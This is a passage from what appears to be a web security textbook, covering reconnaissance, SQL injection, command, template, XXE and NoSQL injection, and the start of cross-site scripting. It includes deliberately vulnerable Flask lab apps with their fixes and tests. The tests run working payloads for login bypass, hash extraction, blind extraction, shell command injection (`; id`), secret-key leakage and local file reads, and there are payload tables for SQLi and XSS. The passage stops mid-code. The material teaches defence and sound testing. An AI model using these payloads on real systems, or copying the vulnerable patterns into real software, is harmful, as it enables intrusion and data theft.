2. **List roles.** Anonymous visitor, normal user, premium user, organisation admin, support staff, super-admin. Create at least two accounts of each role you can get. Access control testing (Chapter 9) depends on having them.
3. **List entry points.** For each request in HTTP history, note every parameter, cookie and header the server seems to read. JSON APIs often accept more fields than the front end sends.
4. **Read the front end.** Single-page applications ship their routes, API paths and sometimes feature flags in JavaScript bundles. Burp's **Target > Site map** collects paths it has seen. Searching the bundles for strings like `/api/`, `admin` and `token` often reveals endpoints the interface never links to.
5. **Find documentation.** Many APIs publish OpenAPI (Swagger) or GraphQL schemas at paths like `/openapi.json`, `/swagger/v1/swagger.json` or `/graphql`. A schema is a map of every operation, including the ones the interface hides.
6. **Fingerprint the stack.** Response headers (`Server`, `X-Powered-By`), cookie names (`JSESSIONID` suggests Java, `PHPSESSID` PHP, `connect.sid` Express), error pages and file extensions hint at the framework. That tells you which flaws are likely: template injection syntax differs by engine, and some frameworks escape output by default while others do not.

### 5.3 Discover content carefully

Content discovery means guessing paths the application does not link to, such as `/backup.zip`, `/admin` or `/.git/`. Tools like ffuf and Gobuster send thousands of requests from wordlists such as SecLists. Against your own lab that is fine. Against a bug bounty target, read the policy first: many programs limit request rates, ban automated scanning, or ask you to identify your traffic with a header. Volume you send to a program's servers is your responsibility.

Some discovery needs no requests to the target at all. `robots.txt` and `sitemap.xml` list paths the owner chose to mention. Certificate Transparency logs record every publicly trusted TLS certificate, so searching them (for example at [crt.sh](https://crt.sh/)) reveals subdomains. Public code repositories and archived copies of the site can expose old endpoints. Passive sources still only show you candidates; whether you may test a discovered host depends entirely on the program's scope (Chapter 17).

A file you should always read is `/.well-known/security.txt`. RFC 9116 standardises it as the place an organisation names its security contact and disclosure policy; `Contact` and `Expires` are required, and `Policy`, `Encryption`, `Acknowledgments`, `Preferred-Languages`, `Canonical` and `Hiring` are optional ([RFC 9116](https://www.rfc-editor.org/rfc/rfc9116)). It tells you where to report and sometimes what the rules are.

### 5.4 Decide what matters

Not every bug matters equally. Before testing a feature, ask what an attacker would want from it and what would hurt the owner most:

- **Data:** whose data does this feature touch, and could I see or change someone else's?
- **Money:** does it move money, credits, discounts or inventory?
- **Privilege:** could it make me more powerful than my role allows?
- **Trust:** does it send email, fetch URLs or run code on my behalf?

A password reset flow, a payment step and an export that runs server-side code deserve more of your time than a contact form. Bug bounty payouts follow impact, and so does the owner's gratitude.

### 5.5 Test systematically

For each feature, walk the chapters of Part II as a checklist. Does input reach a database, shell, template or XML parser (Chapters 6 and 7)? Is it reflected into pages (Chapter 8)? Are objects and functions checked against the current user (Chapter 9)? How does authentication behave at its edges (Chapter 10)? Can another site trigger it (Chapter 11)? Does the server fetch anything I point it at (Chapter 12)? Does it handle files (Chapter 13)? Can its steps be skipped, repeated or raced (Chapter 15)?

Change one thing at a time and keep a baseline response to compare against. When something behaves oddly, stay with it: most serious findings start as a small inconsistency that someone refused to ignore.

### 5.6 Keep notes you can report from

Record for each test: the request, what you changed, the response, and what it tells you. Save interesting requests in Repeater tabs with clear names. Screenshots help, but raw HTTP is better evidence because it can be replayed exactly. Notes kept this way turn into a clear report in minutes (Chapter 18), and they protect you if anyone later asks what you did and when.

### 5.7 Exercises

1. Map Juice Shop: list at least ten features, the roles you can identify, and five API endpoints you found in its JavaScript.
2. Find which framework the book's Chapter 6 lab uses from its responses alone. What clues are there, and what would you expect from a hardened server?
3. Write the `security.txt` file for a fictional company, `shop.example`, with a contact address, an expiry less than a year from today (RFC 9116 recommends that), and a link to its disclosure policy.
4. Rank these Juice Shop features by how much time you would spend on them and say why: product search, customer feedback form, basket, login, password change, order history.

## Part II: Finding and fixing flaws

Part II works through the flaws that matter most in real applications, roughly in the order of the OWASP Top 10:2025, whose categories are A01 Broken Access Control, A02 Security Misconfiguration, A03 Software Supply Chain Failures, A04 Cryptographic Failures, A05 Injection, A06 Insecure Design, A07 Authentication Failures, A08 Software or Data Integrity Failures, A09 Security Logging and Alerting Failures, and A10 Mishandling of Exceptional Conditions ([OWASP Top 10:2025](https://top10.owasp.org/2025/0x00_2025-Introduction/)). The 2025 edition folded server-side request forgery into Broken Access Control; this book still gives it a chapter of its own because it works so differently. Every chapter follows the same pattern: how the flaw arises, how to find it, a lab where you exploit it and fix it, practice targets, and exercises.

## Chapter 6: SQL injection

SQL injection happens when user input is pasted into the text of a database query, so the input can change what the query does. It is one of the oldest web flaws and still one of the most damaging, because a single injectable parameter can expose or change an entire database. The fix is simple and complete: parameterized queries.

### 6.1 How the flaw arises

Consider this line, which builds a login query by joining strings:

```python
# not run: fragment
query = "SELECT * FROM users WHERE username = '" + username + "' AND password_hash = '" + h + "'"
```

With `username = alice` the query is what the developer intended. With `username = admin'--` it becomes:

```sql
SELECT * FROM users WHERE username = 'admin'--' AND password_hash = '...'
```

The quote closes the string early, and `--` starts a comment that removes the password check. The database does exactly what it is told. The flaw is not in the database; it is in letting data become code.

### 6.2 Finding injection points

Any input that might reach a query is a candidate: form fields, URL parameters, JSON values, cookies, and headers that applications log or look up, such as `User-Agent` or `X-Forwarded-For`. Classic probes, sent one at a time in Repeater while watching for differences:

1. **A single quote** `'`. A `500` error or a database error message suggests the quote broke the query's syntax.
2. **Two quotes** `''`. If one quote breaks the page and two fix it, you are almost certainly inside a SQL string.
3. **Boolean pairs.** Append `' AND '1'='1` and then `' AND '1'='2`. If the first returns the normal page and the second returns an empty or different one, your condition is being evaluated.
4. **Time delays.** If nothing visible changes, ask the database to wait: `'||pg_sleep(5)--` on PostgreSQL (or `'; SELECT pg_sleep(5)--` where stacked queries work), `' AND SLEEP(5)-- ` on MySQL, `'; WAITFOR DELAY '0:0:5'--` on Microsoft SQL Server. A five-second delay that appears and disappears with your payload is proof.

Comment syntax differs by database. MySQL needs a space or control character after `--`, so testers write `-- ` or use `#`; SQLite, PostgreSQL and SQL Server accept `--` alone. PortSwigger's SQL injection cheat sheet lists these differences for the major databases ([SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)).

### 6.3 Kinds of SQL injection

- **In-band, error-based.** The application shows database errors, which leak the query and sometimes data.
- **In-band, UNION-based.** You append `UNION SELECT` to pull rows from other tables into the page's normal output.
- **Blind, boolean-based.** The page shows no data, but it behaves differently when your condition is true, so you extract data one yes-or-no question at a time.
- **Blind, time-based.** No visible difference at all; you infer answers from response times.
- **Out-of-band.** The database is made to contact a server you control, for example by DNS. Burp Collaborator (Professional) exists partly for this.
- **Second-order.** Input is stored safely, then later pasted into a query by a different feature, such as a username used in an admin report. You inject in one place and it fires in another.

### 6.4 Lab: exploit and fix a vulnerable login and search

The Chapter 6 lab has a login endpoint and a product search, each with a vulnerable and a fixed implementation. Read the vulnerable branches first: both build SQL by concatenation, and the login handler also returns database errors to the user, including the query.

```python
"""Chapter 6 lab: SQL injection in a login form and a product search."""
import hashlib
import sqlite3

from flask import Flask, g, jsonify, request


def _hash(password: str) -> str:
    # Lab only: a fast unsalted hash keeps the example short. Chapter 10 explains why
    # real systems use a slow, salted password hash such as Argon2id or bcrypt.
    return hashlib.sha256(password.encode()).hexdigest()


def _seed(db: sqlite3.Connection) -> None:
    db.executescript(
        """
        CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT UNIQUE,
                            password_hash TEXT, role TEXT);
        CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT, category TEXT,
                               price REAL, released INTEGER);
        """
    )
    db.executemany(
        "INSERT INTO users (username, password_hash, role) VALUES (?, ?, ?)",
        [("admin", _hash("S3cret-admin-pass!"), "admin"),
         ("alice", _hash("alice-pass-2026"), "user")],
    )
    db.executemany(
        "INSERT INTO products (name, category, price, released) VALUES (?, ?, ?, ?)",
        [("Lockpick practice set", "Gifts", 24.0, 1),
         ("Cipher wheel", "Gifts", 9.5, 1),
         ("Unreleased gadget", "Gifts", 99.0, 0),
         ("Burp mug", "Kitchen", 12.0, 1)],
    )
    db.commit()


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    db = sqlite3.connect(":memory:", check_same_thread=False)
    _seed(db)

    @app.post("/login")
    def login():
        username = request.form.get("username", "")
        password = request.form.get("password", "")
        if secure:
            # FIX: a parameterized query. The driver sends the SQL text and the
            # values separately, so the values can never change the query's structure.
            row = db.execute(
                "SELECT username, role FROM users WHERE username = ? AND password_hash = ?",
                (username, _hash(password)),
            ).fetchone()
        else:
            # VULNERABLE: user input is pasted into the SQL text.
            query = ("SELECT username, role FROM users WHERE username = '" + username +
                     "' AND password_hash = '" + _hash(password) + "'")
            try:
                row = db.execute(query).fetchone()
            except sqlite3.Error as exc:
                # VULNERABLE too: database errors are shown to the user.
                return jsonify(error=str(exc), query=query), 500
        if row is None:
            return jsonify(ok=False), 401
        return jsonify(ok=True, user=row[0], role=row[1])

    @app.get("/products")
    def products():
        category = request.args.get("category", "Gifts")
        if secure:
            rows = db.execute(
                "SELECT name, price FROM products WHERE category = ? AND released = 1",
                (category,),
            ).fetchall()
        else:
            query = ("SELECT name, price FROM products WHERE category = '" + category +
                     "' AND released = 1")
            try:
                rows = db.execute(query).fetchall()
            except sqlite3.Error:
                return jsonify(error="database error"), 500
        return jsonify(products=[{"name": n, "price": p} for n, p in rows])

    return app
```

The tests perform five attacks. Read each one, run it, then try the same payloads by hand in Repeater against `python run_lab.py sqli`.

```python
from labs.sqli import create_app


def login(client, username, password="anything"):
    return client.post("/login", data={"username": username, "password": password})


def test_normal_login_works_in_both_versions():
    for secure in (False, True):
        client = create_app(secure).test_client()
        assert login(client, "alice", "alice-pass-2026").get_json()["ok"] is True
        assert login(client, "alice", "wrong").status_code == 401


def test_comment_bypass_logs_in_as_admin_without_password():
    vulnerable = create_app(secure=False).test_client()
    resp = login(vulnerable, "admin'--")
    assert resp.get_json() == {"ok": True, "role": "admin", "user": "admin"}

    fixed = create_app(secure=True).test_client()
    assert login(fixed, "admin'--").status_code == 401


def test_error_message_leaks_query_structure():
    vulnerable = create_app(secure=False).test_client()
    resp = login(vulnerable, "'")
    assert resp.status_code == 500
    assert "SELECT username, role FROM users" in resp.get_json()["query"]


def test_or_true_reveals_unreleased_products():
    vulnerable = create_app(secure=False).test_client()
    names = [p["name"] for p in
             vulnerable.get("/products", query_string={"category": "Gifts' OR 1=1--"}).get_json()["products"]]
    assert "Unreleased gadget" in names

    fixed = create_app(secure=True).test_client()
    assert fixed.get("/products", query_string={"category": "Gifts' OR 1=1--"}).get_json()["products"] == []


def test_union_attack_reads_the_users_table():
    vulnerable = create_app(secure=False).test_client()
    # Step 1: find the number of columns with ORDER BY.
    assert vulnerable.get("/products", query_string={"category": "Gifts' ORDER BY 2--"}).status_code == 200
    assert vulnerable.get("/products", query_string={"category": "Gifts' ORDER BY 3--"}).status_code == 500
    # Step 2: UNION SELECT two columns from another table.
    payload = "x' UNION SELECT username, password_hash FROM users--"
    rows = vulnerable.get("/products", query_string={"category": payload}).get_json()["products"]
    assert {r["name"] for r in rows} == {"admin", "alice"}
    assert all(len(r["price"]) == 64 for r in rows)  # the SHA-256 hashes

    fixed = create_app(secure=True).test_client()
    assert fixed.get("/products", query_string={"category": payload}).get_json()["products"] == []


def boolean_oracle(client, condition):
    """True if the injected condition holds: the page then lists Gifts products."""
    payload = f"Gifts' AND ({condition})--"
    return bool(client.get("/products", query_string={"category": payload}).get_json()["products"])


def extract_admin_role(client):
    """Blind boolean extraction of one short value, one character at a time."""
    value = ""
    for position in range(1, 10):
        for ch in "abcdefghijklmnopqrstuvwxyz":
            cond = (f"SELECT substr(role,{position},1) FROM users "
                    f"WHERE username='admin'")
            if boolean_oracle(client, f"({cond})='{ch}'"):
                value += ch
                break
        else:
            return value
    return value


def test_blind_boolean_extraction():
    vulnerable = create_app(secure=False).test_client()
    assert boolean_oracle(vulnerable, "1=1") is True
    assert boolean_oracle(vulnerable, "1=2") is False
    assert extract_admin_role(vulnerable) == "admin"

    fixed = create_app(secure=True).test_client()
    assert boolean_oracle(fixed, "1=1") is False
```

Walking through them:

1. **Login bypass.** `admin'--` comments out the password check, so the database returns the admin row.
2. **Error leakage.** A lone `'` produces a syntax error, and the vulnerable handler echoes the query, handing you its structure.
3. **Hidden data.** The search adds `AND released = 1`. The payload `Gifts' OR 1=1--` makes the condition always true and comments out the rest, revealing the unreleased product. This mirrors the PortSwigger Apprentice lab "SQL injection vulnerability in WHERE clause allowing retrieval of hidden data".
4. **UNION extraction.** `ORDER BY 2` succeeds and `ORDER BY 3` fails, so the query returns two columns. `x' UNION SELECT username, password_hash FROM users--` then puts usernames and password hashes where product names and prices belong. In a real database you would first find table and column names from the schema catalogue (`information_schema.tables` and `information_schema.columns` on MySQL, PostgreSQL and SQL Server; `sqlite_master` on SQLite).
5. **Blind boolean extraction.** `boolean_oracle` asks a yes-or-no question by appending `AND (condition)`: products appear only when it is true. `extract_admin_role` then recovers a value one character at a time. This is slow by hand and is exactly what automation does at scale.

In every test the fixed version returns nothing unusual. The parameterized query sends the SQL text and the values separately, so `admin'--` is simply a username that does not exist.

### 6.5 Practice targets

- **Juice Shop:** the "Login Admin" challenge is solvable with a payload in the email field of the login form; later challenges ask you to log in as specific users and to extract the whole user table through the product search API. Watch the error messages Juice Shop returns: they tell you the database is SQLite.
- **DVWA:** the SQL Injection page at Low takes a numeric user ID inside quotes. Try `1' OR '1'='1`, then a UNION that lists users and password hashes. The SQL Injection (Blind) page shows only "exists" or "missing", so use boolean questions. Read the Impossible level's source to see the fix in PHP: a prepared statement with a bound parameter.
- **Web Security Academy:** the SQL injection topic runs from the login-bypass lab "SQL injection vulnerability allowing login bypass" through UNION attacks, examining the database, blind injection with conditional responses, errors and time delays, to out-of-band techniques ([SQL injection labs](https://portswigger.net/web-security/sql-injection)).

### 6.6 About automated tools

sqlmap automates detection and extraction for most databases ([sqlmap](https://sqlmap.org/)). It is excellent for learning what is possible on your lab and on DVWA. On real targets, be careful: its higher `--level` and `--risk` settings send many requests and some payloads can modify data, and many bug bounty programs ban automated exploitation. Once you have confirmed injection by hand, the proof a program needs is usually one harmless query, such as the database version, not a dump.

### 6.7 The fix: parameterized queries everywhere

Use parameterized queries (also called prepared statements with bound parameters) for every query that includes a value from outside the code. The pattern exists in every mainstream language:

```python
# not run: fragment
# Python: sqlite3 uses ? placeholders, psycopg uses %s; never string formatting
cur.execute("SELECT id FROM users WHERE email = %s", (email,))
```

```javascript
// not run: fragment
// Node.js with node-postgres
const { rows } = await pool.query("SELECT id FROM users WHERE email = $1", [email]);
```

```java
// not run: fragment
// Java JDBC
PreparedStatement ps = conn.prepareStatement("SELECT id FROM users WHERE email = ?");
ps.setString(1, email);
```

```php
// not run: fragment
// PHP PDO
$stmt = $pdo->prepare('SELECT id FROM users WHERE email = ?');
$stmt->execute([$email]);
```

The lab above shows the full, working Python version.

Four points trip up teams that think they have already fixed this:

1. **ORMs are safe only when used as designed.** Django, SQLAlchemy, Hibernate and Sequelize parameterize their normal query builders, but every one of them has a raw-SQL escape hatch, and string formatting inside it reintroduces the flaw.
2. **Identifiers cannot be parameters.** Table names, column names and `ORDER BY` directions cannot be bound. If users choose a sort column, map their choice through an allowlist: `{"price": "price", "name": "name"}[choice]`.
3. **Escaping is not a substitute.** Hand-written escaping misses edge cases such as character-set tricks and numeric contexts without quotes. Parameterization removes the problem instead of chasing it.
4. **Defence in depth still helps.** Connect with a database account that has only the privileges the application needs, never return database errors to users, and log query errors so you notice probing. A web application firewall may block common payloads, but it is a speed bump, not a fix.

The OWASP SQL Injection Prevention Cheat Sheet covers each of these in detail ([OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)).

### 6.8 Exercises

1. In the lab, write a UNION payload for `/products` that returns the SQLite version (`sqlite_version()`) as a product name. Why must your SELECT return exactly two columns?
2. Modify `extract_admin_role` to extract the first eight characters of the admin's password hash instead. How many requests does it need in the worst case, and how could you reduce that?
3. The search page lets users sort by a column passed as `?sort=price`. Write a safe implementation in Python.
4. A developer says, "We use an ORM, so we can't have SQL injection." Write two sentences in reply.
5. In DVWA at Medium, the SQL injection input is a dropdown and the value is not quoted. Explain why `mysql_real_escape_string`-style escaping does not help in a numeric context, then exploit it through Burp.

## Chapter 7: Command, template, XML and NoSQL injection

SQL is not the only interpreter that mistakes data for code. Shells, template engines, XML parsers and document databases all have their own syntax, and each one becomes an injection point when user input is pasted into its instructions. The cure follows the same principle every time: keep code and data in separate channels.

### 7.1 OS command injection

Applications sometimes shell out to system tools: `ping` for a network check, ImageMagick for thumbnails, `git` for a code viewer. If user input is joined into a command line that a shell interprets, shell metacharacters let an attacker add commands of their own:

| Characters | Effect in a POSIX shell |
| --- | --- |
| `;` | Run the next command afterwards |
| `&&` and `\|\|` | Run the next command if the first succeeds or fails |
| `\|` | Pipe output into another command |
| `` `cmd` `` and `$(cmd)` | Substitute a command's output |
| newline (`%0a`) | Start a new command |

Detection follows the same idea as SQL injection. Append `; id` or `| whoami` and look for the output. When output is not shown, use a time delay such as `; sleep 5`. In blind cases, testers with Burp Collaborator make the server look up a unique domain name, proving execution out of band.

Command injection usually gives the attacker the server's own privileges, so it is almost always critical. Bug bounty programs expect you to prove it with a harmless command like `id` or `hostname` and to stop there.

### 7.2 Server-side template injection

Template engines such as Jinja2 (Python), Twig (PHP), FreeMarker (Java) and Handlebars (JavaScript) turn templates into HTML. They are safe when the template is fixed and user input is passed in as data. They become dangerous when user input is concatenated into the template source itself, because template syntax can evaluate expressions and, in most engines, reach the underlying language.

The standard probe is a mathematical expression in each engine's syntax: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`. If the page shows `49`, your input was evaluated. James Kettle's original research on the topic gives a decision tree for telling engines apart; for example, `{{7*'7'}}` produces `7777777` in Jinja2 but `49` in Twig ([PortSwigger research](https://portswigger.net/research/server-side-template-injection)). In Jinja2, template injection typically leads to full code execution through Python's object model. The lab stops at reading the application's configuration, which already exposes its secret key.

### 7.3 XML external entities (XXE)

XML documents can declare entities in a document type definition (DTD). An external entity tells the parser to fetch content from a file or URL and insert it:

```xml
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<order><name>&xxe;</name></order>
```

If the parser resolves external entities and the application echoes the value, the attacker reads local files. Pointing the entity at an internal URL turns XXE into server-side request forgery (Chapter 12). Deeply nested internal entities can also exhaust memory, the "billion laughs" denial of service.

XML hides in more places than SOAP APIs: SVG images, Office documents (`.docx` and `.xlsx` are zipped XML), RSS feeds, SAML single sign-on messages and some file importers. Try changing an API's `Content-Type` from JSON to XML too; some frameworks accept both.

Many modern parsers are safe by default. In the versions tested for this book, lxml refused the external entity unless the application explicitly turned resolution on, and Python's standard library parser does not fetch external entities. Older libraries and some Java, .NET and PHP configurations still resolve them, so test anyway.

### 7.4 NoSQL injection

Document databases such as MongoDB take queries as structured objects rather than strings, which removes classic string-breaking injection but creates another problem: operator injection. If an application passes a JSON body straight into a query, an attacker can send an object instead of a string:

```json
{"username": "admin", "password": {"$ne": null}}
```

`{"$ne": null}` means "not equal to null", which matches any password. In PHP and Express applications, the same object can arrive through form encoding as `password[$ne]=x`. Server-side JavaScript operators such as `$where` add code execution risks. The fix is to validate types (a password must be a string) and to avoid passing user-supplied objects into query filters. The Juice Shop has NoSQL challenges in its product review feature.

### 7.5 Lab: three injections and their fixes

The Chapter 7 lab has a DNS lookup that shells out to `getent`, a greeting rendered with Jinja2, and an XML import:

```python
"""Chapter 7 lab: OS command injection, server-side template injection and XXE."""
import re
import subprocess

from flask import Flask, jsonify, render_template_string, request

HOSTNAME = re.compile(r"^(?=.{1,253}$)[A-Za-z0-9](?:[A-Za-z0-9.-]*[A-Za-z0-9])?$")


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    app.config["SECRET_KEY"] = "lab-secret-do-not-reuse"

    @app.get("/lookup")
    def lookup():
        host = request.args.get("host", "localhost")
        if secure:
            # FIX 1: validate against a strict pattern. FIX 2: no shell; the
            # argument list goes straight to the program, so ; | & mean nothing.
            # The "--" is a second layer: even if the pattern is loosened later, a
            # value starting with "-" can never be read as an option.
            if not HOSTNAME.fullmatch(host):
                return jsonify(error="invalid host name"), 400
            result = subprocess.run(["getent", "hosts", "--", host],
                                    capture_output=True, text=True, timeout=5)
        else:
            # VULNERABLE: the input becomes part of a shell command line.
            result = subprocess.run("getent hosts " + host, shell=True,
                                    capture_output=True, text=True, timeout=5)
        return jsonify(output=result.stdout)

    @app.get("/greet")
    def greet():
        name = request.args.get("name", "friend")
        if secure:
            # FIX: the template is a fixed string; the input is passed as data.
            return render_template_string("<p>Hello {{ name }}!</p>", name=name)
        # VULNERABLE: the input becomes part of the template source.
        return render_template_string("<p>Hello " + name + "!</p>")

    @app.post("/import")
    def import_xml():
        data = request.get_data()
        if secure:
            # FIX: defusedxml refuses DTDs with entities, external or not.
            import defusedxml.ElementTree as SafeET
            from defusedxml import DefusedXmlException
            try:
                root = SafeET.fromstring(data)
            except (DefusedXmlException, SafeET.ParseError):
                return jsonify(error="rejected XML"), 400
            return jsonify(name=root.findtext("name"))
        # VULNERABLE: a parser configured to resolve external entities.
        from lxml import etree
        parser = etree.XMLParser(resolve_entities=True, no_network=True)
        root = etree.fromstring(data, parser)
        return jsonify(name=root.findtext("name"))

    return app
```

```python
from labs.injection import create_app


def test_command_injection_runs_a_second_command():
    vulnerable = create_app(secure=False).test_client()
    out = vulnerable.get("/lookup", query_string={"host": "localhost; id"}).get_json()["output"]
    assert "uid=" in out  # the injected `id` command ran

    fixed = create_app(secure=True).test_client()
    resp = fixed.get("/lookup", query_string={"host": "localhost; id"})
    assert resp.status_code == 400
    assert "127.0.0.1" in fixed.get("/lookup", query_string={"host": "localhost"}).get_json()["output"]


def test_option_injection_is_blocked():
    fixed = create_app(secure=True).test_client()
    assert fixed.get("/lookup", query_string={"host": "-s"}).status_code == 400


def test_ssti_evaluates_expressions_and_leaks_config():
    vulnerable = create_app(secure=False).test_client()
    assert b"Hello 49!" in vulnerable.get("/greet", query_string={"name": "{{7*7}}"}).data
    leaked = vulnerable.get("/greet", query_string={"name": "{{config.SECRET_KEY}}"}).data
    assert b"lab-secret-do-not-reuse" in leaked

    fixed = create_app(secure=True).test_client()
    assert b"Hello {{7*7}}!" in fixed.get("/greet", query_string={"name": "{{7*7}}"}).data


def test_xxe_reads_a_local_file(tmp_path):
    secret = tmp_path / "secret.txt"
    secret.write_text("TOP-SECRET-LAB-VALUE")
    payload = f"""<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY xxe SYSTEM "file://{secret}"> ]>
<order><name>&xxe;</name></order>""".encode()

    vulnerable = create_app(secure=False).test_client()
    assert vulnerable.post("/import", data=payload).get_json()["name"] == "TOP-SECRET-LAB-VALUE"

    fixed = create_app(secure=True).test_client()
    assert fixed.post("/import", data=payload).status_code == 400
    ok = b"<order><name>Widget</name></order>"
    assert fixed.post("/import", data=ok).get_json()["name"] == "Widget"


def test_current_lxml_does_not_resolve_external_entities_by_default(tmp_path):
    import pytest
    from lxml import etree
    secret = tmp_path / "secret.txt"
    secret.write_text("TOP-SECRET-LAB-VALUE")
    payload = (f'<?xml version="1.0"?><!DOCTYPE o [<!ENTITY x SYSTEM "file://{secret}">]>'
               '<o><name>&x;</name></o>').encode()
    with pytest.raises(etree.XMLSyntaxError):
        etree.fromstring(payload)  # default parser: external entity left undefined
```

What the tests show:

1. **Command injection.** `localhost; id` makes the shell run `id` after `getent`, and its output appears in the response. The fix validates the host name against a strict pattern and runs `getent` with an argument list and no shell, so `;` has no special meaning. The extra `--` argument tells `getent` that what follows is data, not an option. The second test shows the pattern rejecting a value that starts with `-`; the `--` is a second layer in case the pattern is ever loosened, because `getent hosts -s` would otherwise be read as an option, a separate flaw called argument injection.
2. **Template injection.** `{{7*7}}` renders as 49 and `{{config.SECRET_KEY}}` leaks the key Flask uses to sign session cookies. With that key an attacker can forge any session. In the fix, the template is constant and the name is passed as a variable, so the braces are just text.
3. **XXE.** The vulnerable parser is created with `resolve_entities=True`, and the entity pulls in a local file. `defusedxml` refuses any document that declares entities.
4. **Library defaults.** The last test proves the claim in Section 7.3: the default lxml parser leaves the external entity undefined.

### 7.6 Practice targets

- **DVWA:** the Command Injection page runs `ping` on your input. At Low, any separator works; at Medium, the source strips `&&` and `;` but not `|`; at High, read the filter carefully for a single character it misses. Impossible validates the input as an IP address.
- **Juice Shop:** includes NoSQL injection challenges around product reviews, and XXE challenges that are not available when Juice Shop runs in a Docker container, for safety ([Juice Shop guide: XXE](https://help.owasp-juice.shop/part2/xxe.html)).
- **Web Security Academy:** topics on OS command injection, XXE injection and NoSQL injection, which start with Apprentice-level labs, and server-side template injection, whose labs start at Practitioner level ([all labs](https://portswigger.net/web-security/all-labs)).

### 7.7 The fixes in general

- **Avoid the interpreter.** Use a library instead of a shell command: Python's `socket.getaddrinfo` instead of `getent`, an image library instead of a command-line tool.
- **If you must run a program, never use a shell.** Pass arguments as a list (`subprocess.run([...])` in Python, `execFile` in Node.js, `ProcessBuilder` in Java) and validate inputs against strict allowlists. Put `--` before user-supplied arguments when the program supports it.
- **Templates are code. Never build them from user input.** Pass input as variables. If users must author templates, use a sandboxed engine and treat it as a high-risk feature.
- **Turn off DTDs** in XML parsers, or use a hardened library such as defusedxml in Python. The OWASP XXE Prevention Cheat Sheet gives settings for Java, .NET, PHP and others ([OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)).
- **Validate types** before they reach a NoSQL query, and reject objects where you expect strings.

### 7.8 Exercises

1. In the lab, find two more separators besides `;` that inject a command into `/lookup` in the vulnerable version. Confirm the fixed version rejects them.
2. Explain why the regular expression in the fixed `/lookup` handler alone would not be enough if the code still used `shell=True` with string concatenation. (Hint: think about future changes and other inputs.)
3. Send `{{7*'7'}}` to the vulnerable `/greet` endpoint. What does the result tell you about the engine?
4. Write a JSON login body that would exploit a MongoDB query built as `db.users.findOne({username: req.body.username, password: req.body.password})`. Then write the two lines of validation that stop it.
5. An application accepts `.docx` uploads and extracts the document title. Why is it a candidate for XXE, and how would you test it in your lab?

## Chapter 8: Cross-site scripting

Cross-site scripting (XSS) lets an attacker run their own JavaScript in another user's browser, inside the trusted website's origin. Because the script runs as the site, it can read the page, act as the victim, and steal anything the page can reach. Injection in the OWASP Top 10:2025 includes XSS. The fix is to encode output for the context it lands in, backed by a Content Security Policy.

### 8.1 Three ways XSS arrives

- **Reflected XSS.** The payload travels in the request, usually a URL parameter, and the server echoes it into the response. The attacker must get the victim to open a crafted link.
- **Stored XSS.** The payload is saved, in a comment, a profile name or a support ticket, and served to everyone who views it. It needs no link and can hit administrators who open the stored item.
- **DOM-based XSS.** The flaw lives entirely in front-end JavaScript, which reads attacker-controlled data from a source such as `location.hash` and writes it into a dangerous sink such as `innerHTML`. The server may never see the payload at all.

### 8.2 What an attacker can do with it

Popping an `alert()` box only proves that script runs. Real impact comes from what that script can do as the victim: read anything on the page, including personal data and anti-CSRF tokens; send authenticated requests to change the victim's email, password or payment details; capture keystrokes on a login form; or read the session cookie if it lacks `HttpOnly`. On a page that administrators view, stored XSS can lead to full account takeover of an admin. When you report XSS, describe the impact in these terms rather than "an alert box appears".

### 8.3 Context is everything

Where your input lands determines what breaks out of it, so testing starts with finding the context:

1. Send a harmless unique string, a canary such as `zq7xk`, and search the response for it (Burp's response search, or **Ctrl+F** in the raw view).
2. For each place it appears, note the context and test which special characters survive unencoded.

| Context | Example of where input lands | Characters that break out | Example payload for a lab |
| --- | --- | --- | --- |
| HTML body | `<p>You searched for: INPUT</p>` | `<` `>` | `<img src=x onerror=alert(1)>` |
| Quoted attribute | `<input value="INPUT">` | `"` | `" autofocus onfocus="alert(1)` |
| JavaScript string | `<script>var q = 'INPUT';</script>` | `'` `\` `</script>` | `';alert(1);//` |
| URL attribute | `<a href="INPUT">` | a `javascript:` scheme | `javascript:alert(1)` |

A payload that fails in one context may work in another, and a filter that strips `<script>` may leave `<img onerror>` alone. PortSwigger's XSS cheat sheet lists event handlers and tags by browser support ([XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)).

### 8.4 DOM XSS: sources and sinks

In DOM XSS you read the JavaScript rather than the server's responses. Look for data flowing from a **source** an attacker controls into a **sink** that interprets HTML or code:

- Sources: `location.search`, `location.hash`, `document.referrer`, `postMessage` data, values from `localStorage`.
- Sinks: `innerHTML`, `outerHTML`, `document.write`, `insertAdjacentHTML`, `eval`, `setTimeout` with a string, jQuery's `$()` and `.html()`, and framework escape hatches such as React's `dangerouslySetInnerHTML` and Angular's `bypassSecurityTrustHtml`.

```javascript
// not run: browser-only illustration of a DOM XSS flaw
// URL: https://shop.example/search#<img src=x onerror=alert(1)>
const term = decodeURIComponent(location.hash.slice(1));
document.getElementById("results-title").innerHTML = "Results for " + term;   // VULNERABLE
document.getElementById("results-title").textContent = "Results for " + term; // FIX
```

Burp's built-in browser includes DOM Invader, which traces sources to sinks for you.

### 8.5 Lab: reflected and stored XSS

The Chapter 8 lab is a tiny guestbook with a search box and comments. The vulnerable version builds HTML with f-strings; the fixed version uses a Jinja template, which escapes variables automatically, and adds a Content Security Policy.

```python
"""Chapter 8 lab: reflected and stored cross-site scripting."""
from flask import Flask, make_response, redirect, render_template_string, request

PAGE = """<!doctype html>
<title>Guestbook</title>
<form action="/search"><input name="q" value="{{ q }}"><button>Search</button></form>
<p>You searched for: {{ q }}</p>
<ul>{% for c in comments %}<li>{{ c }}</li>{% endfor %}</ul>
"""


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    comments: list[str] = []

    def render(q: str):
        if secure:
            # FIX 1: Jinja's autoescaping turns < > & " ' into HTML entities.
            html = render_template_string(PAGE, q=q, comments=comments)
            resp = make_response(html)
